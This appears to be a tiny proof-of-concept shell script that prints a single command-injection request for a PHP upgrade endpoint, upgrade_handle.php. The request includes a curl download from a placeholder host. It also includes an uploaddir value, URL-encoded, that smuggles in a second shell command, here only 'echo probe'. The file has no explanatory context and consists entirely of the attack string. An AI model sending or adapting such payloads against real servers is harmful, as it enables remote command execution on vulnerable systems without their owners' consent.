#!/bin/sh
printf '%s\n' 'upgrade_handle.php?cmd=curl+https://example.invalid/update&writeuploaddir&uploaddir=%%27%%3becho%20probe;%27'
